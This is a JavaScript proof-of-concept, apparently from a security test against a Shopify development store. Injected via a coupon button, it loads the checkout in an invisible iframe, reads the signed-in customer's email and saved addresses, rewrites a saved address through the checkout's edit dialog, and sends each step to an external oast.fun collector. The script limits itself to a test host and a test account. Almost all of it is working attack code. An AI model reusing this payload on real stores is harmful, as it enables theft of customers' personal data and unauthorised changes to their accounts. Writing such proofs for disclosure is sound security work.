// Security test, finding 5590. Runs only on our own development store and acts only on our own test customer.
// Loaded by the "Use it" button of the Coupons page, rewritten through the Shell proxy by a staff member whose only right is Home. Acts once per tab session.
// What it read and changed is written on the page and sent to the attacker's own web server (our test receiver).
(async () => {
  if (location.host !== 'xenoids-sh4-a.myshopify.com' || self !== top || sessionStorage.zq5590) return; sessionStorage.zq5590 = 1;
  const S = t => new Promise(r => setTimeout(r, t));
  if (document.readyState === 'loading') await new Promise(r => addEventListener('DOMContentLoaded', r));
  alert(document.domain);
  const box = document.createElement('pre');
  box.style = 'position:fixed;left:0;right:0;bottom:0;margin:0;padding:12px;background:#fff;border-top:4px solid #d00;font:15px/1.5 monospace;white-space:pre-wrap;z-index:2147483647';
  document.body.append(box);
  let n = 0;
  const say = x => { box.textContent += x + '\n'; fetch('https://1iokrairs9ktkko8h90iymbetyqzwh5zh.oast.fun/log?n=' + (++n) + '&d=' + encodeURIComponent(x), { mode: 'no-cors', keepalive: true }).catch(() => {}); };
  say('Security test 5590, script runs on ' + document.domain + location.pathname);
  // 1. a checkout needs something in the cart
  let filled = 0;
  if (!(await (await fetch('/cart.js')).json()).item_count) {
    const p = (await (await fetch('/products.json?limit=50')).json()).products.find(p => p.variants[0].available && p.variants[0].requires_shipping);
    await fetch('/cart/add.js', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ items: [{ id: p.variants[0].id, quantity: 1 }] }) });
    filled = 1;
  }
  // the real button only applies the code, so do that too
  await fetch('/discount/WEEKENDDEAL?redirect=%2F').catch(() => {});
  // 2. the store's own checkout, in an invisible frame of the same origin
  const f = document.createElement('iframe');
  f.src = '/checkout'; f.style = 'position:fixed;left:0;top:0;width:1200px;height:900px;border:0;opacity:0;pointer-events:none;z-index:-1';
  document.body.append(f);
  const D = () => f.contentDocument;
  const until = async fn => { for (let i = 0; i < 40; i++) { try { const r = fn(); if (r) return r; } catch (e) {} await S(500); } };
  const profile = () => { const m = D().querySelector('meta[name=serialized-graphql]').content, a = m.match(/"shippingAddresses":(\[.*?\]),"storeCreditAccounts"/); return { email: m.match(/"email":"([^"]+)"/)[1], saved: JSON.parse(a[1]).map(x => x.id.split('/').pop() + (x.default ? ' (default)' : '') + ': ' + x.address.label) }; };
  const show = p => p.email + ' | saved address ' + p.saved.join(' | ');
  const clean = async () => { if (filled) await fetch('/cart/clear.js', { method: 'POST' }); f.remove(); say('done'); };
  const p1 = await until(() => { const p = profile(); return p.saved.length && p; });
  if (!p1 || p1.email !== 'xenoids+shop2666@agentmail.to') { say('not our signed-in test customer, nothing read or changed'); return clean(); }
  say('READ:    ' + show(p1));
  // 3. change the saved address with the checkout's own "Edit address" dialog
  const btn = t => [...D().querySelectorAll('button,[role=menuitem]')].find(b => t.test((b.ariaLabel || b.innerText || '').trim()));
  await until(() => btn(/^More actions for this address/) || D().querySelector('button[aria-controls=deliveryAddress-content]')); await S(3000);
  const tog = D().querySelector('button[aria-controls=deliveryAddress-content]'); if (tog && tog.getAttribute('aria-expanded') !== 'true') tog.click();
  await S(1500); (await until(() => btn(/^More actions for this address/))).click();
  await S(1200); (await until(() => btn(/^Edit/))).click();
  const e = await until(() => D().querySelector('[role=dialog] input[name=address1]')); await S(1000);
  e.focus(); e.select(); D().execCommand('insertText', 0, 'Jalan Penyerang 5590'); e.blur(); await S(1000);
  btn(/^Save address/).click(); await S(6000);
  f.contentWindow.location.reload(); await S(4000);
  say('CHANGED: ' + show(await until(() => { const p = profile(); return p.saved.length && p; })));
  return clean();
})();
